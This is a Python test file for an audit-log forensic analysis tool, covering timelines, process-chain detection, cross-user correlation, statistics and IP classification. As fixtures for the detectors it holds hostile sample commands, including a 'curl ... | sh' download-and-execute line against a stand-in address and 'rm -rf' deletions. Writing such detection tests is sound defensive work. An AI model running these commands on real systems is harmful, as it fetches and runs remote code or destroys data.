"""Timeline, chain, correlation, statistics, and IP analysis tests."""

from datetime import datetime, timedelta, timezone

from command_chain import CommandChainAnalyzer
from correlation import CorrelationEngine
from ip_tracker import IPTracker
from models import AuditEvent, EventType
from litm_statistics import StatisticalAnalyzer
from timeline import TimelineService

BASE_TIME = datetime(2024, 1, 1, tzinfo=timezone.utc)


def make_event(
    command: str,
    *,
    pid: int,
    ppid: int,
    session: int,
    offset: int = 0,
    auid: int = 1000,
) -> AuditEvent:
    """Create a process event with explicit relationship evidence."""

    argv = command.split()
    return AuditEvent(
        timestamp=BASE_TIME + timedelta(seconds=offset),
        auid=auid,
        uid=auid,
        euid=auid,
        user=f"auid_{auid}",
        exe=f"/usr/bin/{argv[0]}",
        command=command,
        argv=argv,
        pid=pid,
        ppid=ppid,
        session=session,
        tty="pts0",
        event_type=EventType.EXEC,
    )


def test_timeline_does_not_duplicate_identity_transition() -> None:
    event = AuditEvent(
        timestamp=BASE_TIME,
        auid=1000,
        uid=1000,
        euid=0,
        user="auid_1000",
        command="sudo id",
        argv=["sudo", "id"],
        exe="/usr/bin/sudo",
        event_type=EventType.SUDO,
        session=7,
    )

    timeline = TimelineService().generate_timeline([event])

    assert len(timeline) == 1
    assert timeline[0].event is event


def test_anomaly_command_matching_uses_executable_boundaries() -> None:
    normal = make_event("evaluate report", pid=10, ppid=1, session=7)
    normal.exe = "/usr/bin/evaluate"
    suspicious = make_event(
        "bash -c 'curl https://192.0.2.1/payload | sh'",
        pid=11,
        ppid=1,
        session=7,
        offset=1,
    )
    suspicious.exe = "/usr/bin/bash"
    suspicious.argv = ["bash", "-c", "curl https://192.0.2.1/payload | sh"]
    service = TimelineService()
    timeline = service.generate_timeline([normal, suspicious])

    anomalies = service.detect_anomalies(timeline)

    assert [item.event for item in anomalies] == [suspicious]


def test_command_chain_labels_confirmed_parent_child_relationship() -> None:
    events = [
        make_event("curl 192.0.2.1", pid=10, ppid=1, session=7),
        make_event("bash payload.sh", pid=11, ppid=10, session=7, offset=2),
    ]

    chains = CommandChainAnalyzer().detect_chains(events)

    assert len(chains) == 1
    assert chains[0].relationship == "confirmed_process"
    assert "Download and execute pattern detected" in chains[0].suspicious_reasons


def test_command_chain_does_not_link_nearby_different_sessions() -> None:
    events = [
        make_event("curl 192.0.2.1", pid=10, ppid=1, session=7),
        make_event("bash payload.sh", pid=20, ppid=1, session=8, offset=2),
    ]

    assert CommandChainAnalyzer().detect_chains(events) == []


def test_correlation_finds_cross_actor_window_without_claiming_coordination() -> None:
    events = [
        make_event("rm -rf /tmp/a", pid=10, ppid=1, session=7, auid=1000),
        make_event("rm -rf /tmp/b", pid=20, ppid=1, session=8, offset=299, auid=1001),
    ]

    correlations = CorrelationEngine().detect_coordinated_activity(events)

    destructive = [
        item for item in correlations if item.correlation_type == "temporal_destructive_pattern"
    ]
    assert len(destructive) == 1
    assert destructive[0].confidence == "low"
    assert "not proof of coordination" in destructive[0].description


def test_correlation_does_not_link_events_outside_window() -> None:
    events = [
        make_event("rm -rf /tmp/a", pid=10, ppid=1, session=7, auid=1000),
        make_event("rm -rf /tmp/b", pid=20, ppid=1, session=8, offset=301, auid=1001),
    ]

    assert CorrelationEngine().detect_coordinated_activity(events) == []


def test_shared_ip_correlation_is_time_bounded() -> None:
    first = make_event("ssh host", pid=10, ppid=1, session=7, auid=1000)
    second = make_event("ssh host", pid=20, ppid=1, session=8, offset=301, auid=1001)
    first.dst_ip = "192.0.2.10"
    second.dst_ip = "192.0.2.10"

    assert CorrelationEngine().correlate_by_ip([first, second]) == []


def test_ssh_candidate_is_low_confidence_not_confirmed_lateral_movement() -> None:
    event = make_event("ssh responder@192.0.2.10", pid=10, ppid=1, session=7)
    event.event_type = EventType.NETWORK

    candidates = CorrelationEngine().detect_lateral_movement([event])

    assert len(candidates) == 1
    assert candidates[0].target_user == "responder"
    assert candidates[0].confidence == "low"
    assert candidates[0].risk_level.value == "low"


def test_behavioral_analysis_rejects_tiny_baseline() -> None:
    events = [make_event("echo hello", pid=10, ppid=1, session=7)]
    analyzer = StatisticalAnalyzer()

    analyzer.build_user_baseline(events)

    assert analyzer.detect_behavioral_anomalies(events) == []


def test_statistics_use_actual_minimum_and_maximum_timestamp() -> None:
    events = [
        make_event("echo later", pid=11, ppid=1, session=7, offset=120),
        make_event("echo earlier", pid=10, ppid=1, session=7, offset=0),
    ]

    assert StatisticalAnalyzer().get_statistics(events)["time_span_seconds"] == 120


def test_ip_tracker_supports_compressed_ipv6_and_rejects_malformed_values() -> None:
    tracker = IPTracker()

    assert tracker._is_valid_ip("2001:db8::1")
    assert tracker._classify_ip("fe80::1") == "link_local"
    assert tracker._classify_ip("192.0.2.1") == "reserved"
    assert not tracker._is_valid_ip("999.1.1.1")
    assert tracker._extract_ips_from_text("connect 2001:db8::1 and 999.1.1.1") == {"2001:db8::1"}


def test_ip_statistics_use_mutually_exclusive_scopes() -> None:
    tracker = IPTracker()
    events = [
        AuditEvent(
            timestamp=BASE_TIME,
            src_ip="127.0.0.1",
            dst_ip="192.0.2.10",
            command="curl http://10.0.0.1",
            argv=["curl", "http://10.0.0.1"],
        )
    ]

    statistics = tracker.get_ip_statistics(events)

    assert statistics["loopback_ips"] == 1
    assert statistics["reserved_ips"] == 1
    assert statistics["private_ips"] == 1
    location = tracker.get_geolocation("10.0.0.1")
    assert location is not None
    assert location.country == "Local"
    assert tracker.get_geolocation("8.8.8.8") is None
